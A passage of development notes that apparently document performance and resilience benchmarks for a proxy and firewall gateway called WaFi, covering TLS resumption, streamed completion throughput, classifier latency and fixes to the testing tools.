| P4, 64 clients | full TLS 1.3 handshakes, proxy CPU each | 5,367/s, **408 µs** | 5,243/s, 708 µs |
| P4, 64 clients | sessions resumed | 99.2% | 99.8% |
| P4, 512 clients | sessions resumed | 11.8% | **99.1%** |
| P5, 100,000 idle connections | memory a connection | 16.6 KiB | **14.9 KiB** |
| P5, 100,000 idle connections | handshake p99, first response p99 | **2.3 ms, 2.2 ms** | 2.5 ms, 2.9 ms |
| R5 flap (upstream down 10 s) | failed while down; recovery | 100%; 1 s | 100%; 1 s |
| R5 blackhole (upstream dropping packets 10 s) | p99 while black-holed; how it fails | 10.7 s; 177 answered 502, 5 timed out | 10.8 s; 64 timed out |
| R5 errors (half the answers 503) | upstream requests per client request (retries) | 1.0 | 1.0 |
| O2 rule update under load | seconds to effect; failed requests | 2; **0** | 2; 63 |

The 11.8% resumption at 512 clients came from rustls's default in-memory
session cache of 256 entries: more returning clients than that evicted
each other, where nginx issues stateless tickets. The gateway now sets a
ticketer (`crates/wafi-core/src/edge/tls.rs`).

### L1 streamed completions (2026-12-27)

Mock backend: 50 ms to the first token, then 200 tokens a second, 64
tokens; each completion on a new TLS connection. Build `994dfa3` (the
stream read in the client's connection). The harness was later changed
(above), so these rows are not comparable with the 2026-12-29 ones.

| Streams | CPU | Tokens/s | First token p50 / p99 (direct: 52 / 53–70 ms) | Gap p99 |
| ---: | ---: | ---: | ---: | ---: |
| 500 | 2.14 cores (29 µs a token) | 72k | 52 / 61 ms | 8.5 ms |
| 1,000 | 3.83 | 137k | 58 / 80 ms | 13.2 ms |
| 2,000 | 3.97 (saturated) | 225k | 126 / 208 ms | 71 ms |

Before `994dfa3`: 33 µs a token at 500 streams, and 182k tokens/s with 246
/ 367 ms to the first token at 2,000. What a token costs is mostly the
kernel: one read from the backend and one TLS write to the client (system
calls are 42% of the CPU).

### L2 the classifier in the gateway, first measurement (2026-12-27)

Completions a second and first-token p50 with the classifier on (defaults,
every prompt different):

| Streams | Off: completions/s, first token p50 | On (f16) | On (int8) |
| ---: | ---: | ---: | ---: |
| 10 | 23/s, 52 ms | 20/s, 98 ms (p99 363) | 21/s, 80 ms (p99 178) |
| 50 | 115/s, 52 ms | 39/s, 913 ms | 56/s, 511 ms |
| 200 | 450/s, 52 ms | 65/s, 3.05 s (verdicts time out and pass) | |

## Notes on the tools

- **Engine switching.** `bench-proxy` stops every engine and waits for
  :443 to be free before starting the next; a leftover engine sharing the
  port (`SO_REUSEPORT`) would otherwise take part of the next one's
  traffic.
- **Tool fixes.** go-ftw's cloud mode (`scripts/perf/proxies/go-ftw-cloud.patch`);
  GoTestWAF panics on a random delay of 0 (1 ms is used); h2spec's release
  binary offers only TLS 1.2 (it is rebuilt with a current Go).
- **Security findings.** A scenario that finds a weakness in WaFi records
  it in [security/findings.md](../security/findings.md) with its fix and
  regression test (the repository is private since 2026-12-28;
  docs/development/decisions.md).
